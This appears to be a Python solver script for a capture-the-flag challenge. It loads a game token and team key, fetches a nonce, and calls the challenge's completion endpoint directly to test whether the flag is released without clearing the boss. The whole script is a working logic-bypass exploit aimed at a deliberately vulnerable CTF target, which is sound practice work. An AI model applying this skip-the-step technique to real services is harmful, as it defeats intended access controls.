#!/usr/bin/env python3
"""Check whether Game 2's completion API binds the flag to a boss clear."""

from __future__ import annotations

import json
from pathlib import Path

import requests


BASE = "https://pointeroverflowctf.com/api/challenges/48"


def read_credential(name: str) -> str:
    value = Path(name).read_text(encoding="utf-8").strip()
    if not value:
        raise RuntimeError(f"missing or empty {name}")
    return value


def main() -> None:
    headers = {
        "X-POCTF-GAME-TOKEN": read_credential("game.token"),
        "X-POCTF-TEAM-KEY": read_credential("team.key"),
    }
    instance = requests.get(f"{BASE}/instance", headers=headers, timeout=15)
    instance.raise_for_status()
    nonce = instance.json().get("nonce")
    if not isinstance(nonce, str) or not nonce:
        raise RuntimeError("no nonce in instance response")
    headers["X-POCTF-CHALLENGE-NONCE"] = nonce
    complete = requests.post(f"{BASE}/complete", headers=headers, json={}, timeout=15)
    try:
        result = complete.json()
    except ValueError:
        result = {"raw_response": complete.text}
    if not complete.ok:
        print(json.dumps({"status": complete.status_code, "response": result}, indent=2))
        complete.raise_for_status()
    print(json.dumps(result, indent=2, sort_keys=True))
    marker = result.get("marker")
    if isinstance(marker, str) and marker.startswith("POCTF{"):
        print(f"[+] FLAG: {marker}")
    else:
        raise RuntimeError("completion endpoint did not return a flag")


if __name__ == "__main__":
    main()
